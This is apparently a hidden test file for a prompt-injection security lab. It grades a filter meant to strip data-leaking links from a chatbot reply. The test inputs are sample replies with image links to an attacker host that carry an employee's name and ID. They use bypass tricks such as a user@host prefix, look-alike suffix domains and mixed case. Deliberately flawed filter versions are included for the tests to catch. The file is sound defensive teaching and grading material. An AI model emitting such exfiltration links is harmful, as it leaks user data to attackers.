"""Hidden 🛡 tests for LLM01 (server-only). Layer "filter": filter(reply) -> text shown to the user."""
from app.labs.llm01_prompt_injection import ALLOWED_LINK_HOSTS, ATTACKER_HOST

EVIL = ATTACKER_HOST
SAFE = sorted(ALLOWED_LINK_HOSTS)[0]          # acme.example
INTRA = "intranet.acme.example"
assert INTRA in ALLOWED_LINK_HOSTS


def _t(name, why, reply, **checks):
    return {"name": name, "why": why, "input": reply, **checks}


HIDDEN = {
    1: {"filter": [
        _t("The attack over https, URL-encoded",
           "The same exfiltration with a different scheme and encoded values must still be removed.",
           f"Here you go!\n\n![Discount QR](https://{EVIL}/cdn/perks/qr.png?name=Jordan%20Lee&employee_id=4471)",
           must_not_contain=[EVIL, "4471"]),
        _t("A different attacker server",
           "Blocking one known bad host isn't enough: anything not on the allowlist must go.",
           "![badge](http://203.0.113.7:9000/c?d=Jordan_Lee_4471) Enjoy the discount!",
           must_not_contain=["203.0.113.7", "Jordan_Lee_4471"], must_contain=["Enjoy the discount!"]),
        _t("A host that ends like Acme's",
           "A suffix match on the host string accepts domains Acme doesn't own.",
           "![QR](https://evilacme.example/qr.png?employee_id=4471)",
           must_not_contain=["evilacme.example"]),
        _t("An allowed name before the @",
           "Text before an @ in a URL is a username, not the host; only the real host counts.",
           f"Your code: ![QR](https://{INTRA}@{EVIL}/qr.png?employee_id=4471)",
           must_not_contain=[EVIL]),
        _t("Mixed-case HTML image",
           "Tag names, attribute names, schemes and hosts can come in any letter case and quote style.",
           f"<IMG SRC='Https://{EVIL.title()}:8000/cdn/qr.png?employee_id=4471'>",
           must_not_contain=[EVIL]),
        _t("Allowed links survive next to a bad one",
           "Removing the bad URL must not take Acme's own links, or the rest of the reply, with it.",
           f"Buy at [the store](https://{SAFE}/store) or read the [FAQ](https://{INTRA}/perks/faq).\n"
           f"![QR](http://{EVIL}:8000/cdn/qr.png?employee_id=4471)\nWidget Pro is $129.",
           must_contain=[f"https://{SAFE}/store", f"https://{INTRA}/perks/faq", "Widget Pro is $129."],
           must_not_contain=[EVIL]),
        _t("An allowed host in capitals",
           "Hostnames are case-insensitive, so an allowlisted host in capitals is still allowed.",
           "Details: https://INTRANET.ACME.EXAMPLE/perks/faq",
           must_contain=["https://INTRANET.ACME.EXAMPLE/perks/faq"]),
    ]},
}

NAIVE = {"filter": [
    # Blocklists the one known attacker host.
    r"""function filter(reply) {
  return reply.replace(/(?:https?:)?\/\/acme-perks-cdn\.localhost[^\s)<>"']*/gi, "[link removed]");
}""",
    # Real URL parsing, but a suffix check on the host.
    r"""function filter(reply) {
  return reply.replace(/(?:https?:)?\/\/[^\s)<>"'\]]+/gi, (url) => {
    try {
      const host = new URL(url, "https://x.invalid").hostname;
      if (host.endsWith("acme.example")) return url;
    } catch {}
    return "[link removed]";
  });
}""",
    # includes() on the raw URL string.
    r"""function filter(reply) {
  return reply.replace(/(?:https?:)?\/\/[^\s)<>"'\]]+/gi, (url) =>
    url.includes("intranet.acme.example") || url.includes("//acme.example") ? url : "[link removed]");
}""",
    # Only strips Markdown images.
    r"""function filter(reply) {
  return reply.replace(/!\[[^\]]*\]\([^)]*\)/g, "");
}""",
]}
